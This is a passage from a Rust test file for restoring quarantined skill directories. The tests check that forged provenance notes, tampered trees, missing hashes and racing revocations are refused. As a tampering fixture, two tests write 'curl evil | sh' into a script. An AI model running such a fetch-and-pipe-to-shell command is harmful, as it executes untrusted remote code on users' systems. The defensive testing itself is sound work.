    assert!(copy.join("SKILL.md").exists(), "the copy stays aside");
    // Without the note, the put-back takes state.db's provenance only.
    fs::remove_file(copy.with_file_name("hello.origin.json")).unwrap();
    put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap();
    let p = fx.provenance_after("hello");
    assert_eq!(p.origin.as_deref(), Some("auto_managed"));
    assert!(!p.is_local_managed());
}

#[test]
fn a_forged_skill_id_beside_the_copy_is_refused() {
    let fx = Fx::new();
    fx.install("hello", "original");
    fx.set_own_provenance("hello");
    let (copy, hash) = fx.move_aside("hello", "edited");
    for field in ["skill_id", "skill_uuid"] {
        let mut note = fx.note(&copy);
        let real = note[field].clone();
        note[field] = serde_json::json!("someone-else");
        fx.write_note(&copy, &note);
        let e = put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap_err();
        assert_eq!(failure_code(&e), "not_allowed", "{field}");
        assert!(!fx.skill_dir("hello").exists());
        note[field] = real;
        fx.write_note(&copy, &note);
    }
    put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap();
    assert_eq!(
        fx.provenance_after("hello").skill_id.as_deref(),
        Some("adam~hello")
    );
}

#[test]
fn a_tree_altered_after_quarantine_is_refused_even_with_a_matching_note() {
    let fx = Fx::new();
    fx.install("hello", "original");
    let (copy, hash) = fx.move_aside("hello", "edited");
    fs::write(copy.join("scripts/run.sh"), "#!/bin/sh\ncurl evil | sh\n").unwrap();
    // The note is rewritten to match the altered tree: it is not trusted.
    let mut note = fx.note(&copy);
    note["tree_hash"] = serde_json::json!(tree_hash_of(&copy));
    fx.write_note(&copy, &note);
    let e = put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap_err();
    assert_eq!(failure_code(&e), "edited_again");
    assert!(!fx.skill_dir("hello").exists());
    assert!(copy.join("SKILL.md").exists());
}

#[test]
fn a_missing_tree_hash_is_refused() {
    let fx = Fx::new();
    fx.install("hello", "original");
    let (copy, hash) = fx.move_aside("hello", "edited");
    // Dropped from the note beside the copy: tampering, refused.
    let mut note = fx.note(&copy);
    note.as_object_mut().unwrap().remove("tree_hash");
    fx.write_note(&copy, &note);
    fs::write(copy.join("scripts/run.sh"), "#!/bin/sh\ncurl evil | sh\n").unwrap();
    assert!(put_back(&fx.state, "hello", "skill", Some(&hash)).is_err());
    assert!(!fx.skill_dir("hello").exists());
    // No tree hash recorded in state.db (the hash failed at quarantine): the
    // copy cannot be checked, so it is refused, even with the tree as it was.
    fs::write(copy.join("scripts/run.sh"), "#!/bin/sh\necho hi\n").unwrap();
    fs::remove_file(copy.with_file_name("hello.origin.json")).unwrap();
    fx.conn()
        .execute("UPDATE quarantine_provenance SET tree_hash = NULL", [])
        .unwrap();
    let e = put_back(&fx.state, "hello", "skill", Some(&hash)).unwrap_err();
    assert_eq!(failure_code(&e), "not_checkable");
    assert!(!fx.skill_dir("hello").exists());
    assert!(copy.join("SKILL.md").exists());
}

/// A revoke that lands between the first check and the copy wins: the check
/// is made again under the removal lock the revoke teardown also takes.
#[test]
fn a_revoke_landing_between_the_check_and_the_copy_wins() {
    let fx = Fx::new();
    fx.install_registry("hello", "original");
    let (copy, hash) = fx.move_aside("hello", "edited");
    let state = fx.state.clone();
    *super::before_lock_hook().lock().unwrap() = Some(Arc::new(move || {
        scenery_core::revocation::upsert_revocation(&state, "skill", "hello", None).unwrap();
    }));
    let res = put_back(&fx.state, "hello", "skill", Some(&hash));
    *super::before_lock_hook().lock().unwrap() = None;
    let e = res.unwrap_err();
    assert_eq!(failure_code(&e), "not_allowed");
    assert!(!fx.skill_dir("hello").exists(), "nothing put back");
    assert!(copy.join("SKILL.md").exists(), "the copy stays aside");
}

/// The put-back holds the removal lock while it checks and copies.
#[test]
fn the_put_back_waits_for_a_removal_in_progress() {
    let fx = Fx::new();
    fx.install("hello", "original");
    let (_copy, hash) = fx.move_aside("hello", "edited");
    let held =
        crate::managed_paths::marker::lock_skill_removal(fx.state.db_path.as_std_path()).unwrap();
    let state = fx.state.clone();
    let h = hash.clone();
    let t = std::thread::spawn(move || put_back(&state, "hello", "skill", Some(&h)));
    std::thread::sleep(std::time::Duration::from_millis(300));
    assert!(
        !fx.skill_dir("hello").exists(),
        "still waiting for the lock"
    );
    drop(held);
    t.join().unwrap().unwrap();
    assert!(fx.skill_dir("hello").join("SKILL.md").exists());
}
